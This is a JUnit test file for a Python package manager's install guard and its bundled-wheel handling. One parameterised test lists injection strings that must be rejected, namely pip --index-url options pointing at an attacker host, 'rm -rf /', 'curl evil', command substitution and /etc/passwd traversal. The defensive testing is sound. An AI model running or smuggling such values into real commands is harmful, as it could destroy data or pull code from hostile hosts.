package com.gaskony.python3.gateway;

import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;

import static org.assertj.core.api.Assertions.assertThat;

/**
 * Regression tests for the pip argument-injection guard.
 *
 * <p>{@code Python3PackageManager.isValidPackageSpec} must:</p>
 * <ul>
 *   <li>Reject specs starting with {@code -} (option-injection vector,
 *       e.g. {@code --index-url=http://attacker/}, {@code -r requirements.txt}).</li>
 *   <li>Reject specs containing shell metacharacters / path traversal /
 *       whitespace (defence in depth — even though ProcessBuilder doesn't shell-escape).</li>
 *   <li>Accept normal PEP 503 distribution names with optional version specifiers.</li>
 * </ul>
 */
class Python3PackageManagerTest {

    /**
     * Specs that MUST be rejected. These are the exact attack strings called out
     * in the remediation plan and the {@code xc-security.md} report:
     * pip option injection, shell metacharacters, path traversal.
     */
    @ParameterizedTest
    @ValueSource(strings = {
            "-r requirements.txt",
            "--index-url=http://attacker/",
            "--index-url http://attacker/",
            "--extra-index-url=http://attacker/",
            "-i http://attacker/",
            "pkg; rm -rf /",
            "pkg && rm -rf /",
            "pkg || curl evil",
            "pkg`whoami`",
            "pkg$(id)",
            "../../../etc/passwd",
            "/etc/passwd",
            "git+https://attacker/evil.git",
            "https://attacker/evil.whl",
            "file:///etc/passwd",
            "pkg with space",
            "pkg\nrm -rf /",
            "",
            "  ",
            "-",
            "--",
            "--user"
    })
    void rejectsMaliciousSpecs(String spec) {
        assertThat(Python3PackageManager.isValidPackageSpec(spec))
                .as("spec %s must be rejected", spec)
                .isFalse();
    }

    /**
     * Specs that MUST be accepted. These match the PEP 503 distribution name with
     * optional version specifier — the only forms the install/uninstall endpoints
     * are intended to support.
     */
    @ParameterizedTest
    @ValueSource(strings = {
            "requests",
            "requests==2.31.0",
            "numpy>=1.0",
            "Django",
            "django",
            "Flask>=2.0.0",
            "scipy<=1.11.0",
            "pyyaml!=6.0.1",
            "package~=1.4.2",
            "pkg.with.dots",
            "pkg-with-dashes",
            "pkg_with_underscores",
            "a",
            "a1",
            "1package",  // PEP 503 allows leading digit
            "pkg==1.0.0+local",
            "pkg==1.0.0!1"
    })
    void acceptsValidSpecs(String spec) {
        assertThat(Python3PackageManager.isValidPackageSpec(spec))
                .as("spec %s must be accepted", spec)
                .isTrue();
    }

    @Test
    void rejectsNullSpec() {
        assertThat(Python3PackageManager.isValidPackageSpec(null)).isFalse();
    }

    // ===== v4.3.6: bundled-wheel resolution (workflow-8 defect) =====
    //
    // packages.json's wheel filenames had drifted from the actually bundled
    // files (and contained literal "{platform}" placeholders), so installs
    // failed with "Wheel not found in resources". Resolution now scans the
    // bundled directory and matches by PEP 503-normalised distribution name.

    @Test
    void findBundledWheel_matchesNormalisedNames() {
        java.util.List<String> bundled = java.util.List.of(
            "charset_normalizer-3.4.4-cp311-cp311-manylinux2014_x86_64.whl",
            "python_dateutil-2.9.0.post0-py2.py3-none-any.whl",
            "requests-2.32.5-py3-none-any.whl");
        assertThat(Python3PackageManager.findBundledWheel(bundled, "requests"))
            .isEqualTo("requests-2.32.5-py3-none-any.whl");
        assertThat(Python3PackageManager.findBundledWheel(bundled, "python-dateutil"))
            .isEqualTo("python_dateutil-2.9.0.post0-py2.py3-none-any.whl");
        assertThat(Python3PackageManager.findBundledWheel(bundled, "charset-normalizer"))
            .isEqualTo("charset_normalizer-3.4.4-cp311-cp311-manylinux2014_x86_64.whl");
        assertThat(Python3PackageManager.findBundledWheel(bundled, "numpy")).isNull();
    }

    /** The size served is what the module carries for this platform; these tests run on Linux x64. */
    @Test
    void theCatalogueSizesAreThoseOfTheBundledWheels(@org.junit.jupiter.api.io.TempDir java.nio.file.Path tmp)
            throws Exception {
        java.util.Map<String, Long> bytes = new java.util.HashMap<>();
        try (var wheels = java.nio.file.Files.list(
                java.nio.file.Path.of("src/main/resources/python-packages/linux-x64"))) {
            for (java.nio.file.Path wheel : (Iterable<java.nio.file.Path>) wheels::iterator) {
                String name = wheel.getFileName().toString().split("-")[0].toLowerCase();
                bytes.put(name, java.nio.file.Files.size(wheel));
            }
        }
        var catalogue = new Python3PackageManager(tmp, "python3").getPackageCatalog();
        assertThat(catalogue).containsKeys("jedi", "web", "datascience");
        for (var bundle : catalogue.values()) {
            long total = bundle.pipPackages.stream()
                    .mapToLong(p -> bytes.getOrDefault(p.replace('-', '_'), 0L)).sum();
            assertThat(total).isPositive();
            assertThat(bundle.sizeMb).isEqualTo(Math.round(total * 10 / 1048576.0) / 10.0);
        }
    }

    @Test
    void aBundleWhoseSizeCannotBeReadStaysInTheCatalogueWithNone(
            @org.junit.jupiter.api.io.TempDir java.nio.file.Path tmp) {
        var catalogue = new Python3PackageManager(tmp, "python3") {
            @Override
            java.net.URL bundledWheel(String platform, String wheel) {
                return wheel.startsWith("jedi") ? null : super.bundledWheel(platform, wheel);
            }
        }.getPackageCatalog();
        assertThat(catalogue).containsKeys("jedi", "web", "datascience");
        assertThat(catalogue.get("jedi").sizeMb).isZero();
        assertThat(catalogue.get("web").sizeMb).isPositive();
    }

    /** Only an x86-64 Windows or Linux Python takes the compiled wheels: not ARM, and not macOS. */
    @Test
    void onlyAnX64PythonOfTheSameSystemTakesTheCompiledWheels() {
        java.util.List<String> wheels = java.util.List.of("idna-3.20-py3-none-any.whl",
                "charset_normalizer-3.5.3-cp311-cp311-manylinux2014_x86_64.whl");
        assertThat(Python3PackageManager.forInterpreter(wheels, "linux-x64", "linux-x86_64")).isEqualTo(wheels);
        assertThat(Python3PackageManager.forInterpreter(wheels, "windows-x64", "win-amd64")).isEqualTo(wheels);
        for (String other : java.util.List.of("linux-aarch64", "macosx-14.0-arm64", "macosx-10.9-x86_64", "")) {
            assertThat(Python3PackageManager.forInterpreter(wheels, "linux-x64", other)).as(other)
                    .containsExactly(wheels.get(0));
        }
        assertThat(Python3PackageManager.forInterpreter(wheels, "windows-x64", "win-arm64")).containsExactly(wheels.get(0));
    }

    /** A manager whose Python says it was built for {@code platform}; pip is recorded, and fails for a matching word. */
    private static Python3PackageManager managerFor(java.nio.file.Path tmp, String platform, String failing,
            java.util.List<String> pip) throws Exception {
        java.nio.file.Path python = tmp.resolve("python");
        java.nio.file.Files.writeString(python, "#!/bin/sh\necho " + platform + "\n");
        assertThat(python.toFile().setExecutable(true)).isTrue();
        return new Python3PackageManager(tmp.resolve("data"), python.toString()) {
            @Override
            PipResult executeProcess(java.util.List<String> command, long timeoutSeconds) {
                String last = command.get(command.size() - 1);
                String what = last.substring(last.lastIndexOf('/') + 1);
                pip.add(what);
                boolean fails = failing != null && what.startsWith(failing);
                return new PipResult(!fails, fails ? "no network" : "OK");
            }
        };
    }

    /** The installer picks from the usable wheels: an ARM Python is never handed an x86-64 one. */
    @Test
    void anArmPythonInstallsThePureWheelsAndTheRestFromPyPI(@org.junit.jupiter.api.io.TempDir java.nio.file.Path tmp)
            throws Exception {
        java.util.List<String> pip = new java.util.ArrayList<>();
        var result = managerFor(tmp, "linux-aarch64", null, pip).installPackage("web");
        assertThat(result.success).as(result.message).isTrue();
        assertThat(pip).contains("charset-normalizer").noneMatch(p -> p.contains("x86_64"));
        assertThat(pip).filteredOn(p -> p.endsWith(".whl")).hasSize(4).allMatch(p -> p.endsWith("-any.whl"));
    }

    @Test
    void anOfflineArmInstallLeavesNothingInstalled(@org.junit.jupiter.api.io.TempDir java.nio.file.Path tmp)
            throws Exception {
        java.util.List<String> pip = new java.util.ArrayList<>();
        var manager = managerFor(tmp, "linux-aarch64", "charset-normalizer", pip);
        var result = manager.installPackage("web");
        assertThat(result.success).isFalse();
        assertThat(result.message).contains("PyPI install failed").doesNotContain("Already installed");
        assertThat(pip).containsExactly("charset-normalizer");
        assertThat(manager.getInstalledPackages()).isEmpty();
    }

    @Test
    void whatABundleInstalledBeforeItFailedIsRecorded(@org.junit.jupiter.api.io.TempDir java.nio.file.Path tmp)
            throws Exception {
        java.util.List<String> pip = new java.util.ArrayList<>();
        var manager = managerFor(tmp, "linux-x86_64", "urllib3", pip);
        var result = manager.installPackage("web");
        assertThat(result.success).isFalse();
        assertThat(result.message).contains("Failed to install wheel: urllib3").contains("Already installed by this attempt: requests.");
        assertThat(manager.getInstalledPackages()).containsExactly("requests");
        assertThat(manager.isInstalled("web")).isFalse();
    }

    /** In the module the wheels are entries of a jar. */
    @Test
    void theSizeOfAResourceInAJarIsItsOwn(@org.junit.jupiter.api.io.TempDir java.nio.file.Path tmp) throws Exception {
        java.nio.file.Path jar = tmp.resolve("a.jar");
        try (var out = new java.util.jar.JarOutputStream(java.nio.file.Files.newOutputStream(jar))) {
            out.putNextEntry(new java.util.jar.JarEntry("wheel"));
            out.write(new byte[1234]);
        }
        assertThat(Python3PackageManager.resourceSize(
                java.net.URI.create("jar:" + jar.toUri() + "!/wheel").toURL())).isEqualTo(1234);
    }

    @Test
    void everyCatalogueBundleResolvesAllPipPackagesOnLinux() throws Exception {
        // On linux-x64 every pip package in every catalogue bundle must either
        // resolve to a bundled wheel or be a known PyPI-fallback (binary wheels
        // deliberately not shipped for size). Guards against future drift
        // between packages.json and the bundled resources.
        java.util.Set<String> pypiFallbacks = java.util.Set.of(
            "numpy", "pandas", "matplotlib", "contourpy", "kiwisolver", "pillow");

        java.nio.file.Path tmp = java.nio.file.Files.createTempDirectory("pkgmgr-test");
        try {
            Python3PackageManager mgr = new Python3PackageManager(tmp, "python3");
            java.util.List<String> bundled = mgr.listBundledWheels("linux-x64");
            assertThat(bundled).isNotEmpty();

            for (var entry : mgr.getPackageCatalog().entrySet()) {
                for (String pipName : entry.getValue().pipPackages) {
                    String wheel = Python3PackageManager.findBundledWheel(bundled, pipName);
                    if (wheel == null) {
                        assertThat(pypiFallbacks)
                            .as("'%s' (bundle '%s') is neither bundled for linux-x64 nor a"
                                + " declared PyPI fallback — packages.json and the bundled"
                                + " wheels have drifted again", pipName, entry.getKey())
                            .contains(pipName);
                    }
                }
            }
        } finally {
            try (var stream = java.nio.file.Files.walk(tmp)) {
                stream.sorted(java.util.Comparator.reverseOrder())
                      .forEach(p -> p.toFile().delete());
            }
        }
    }
}
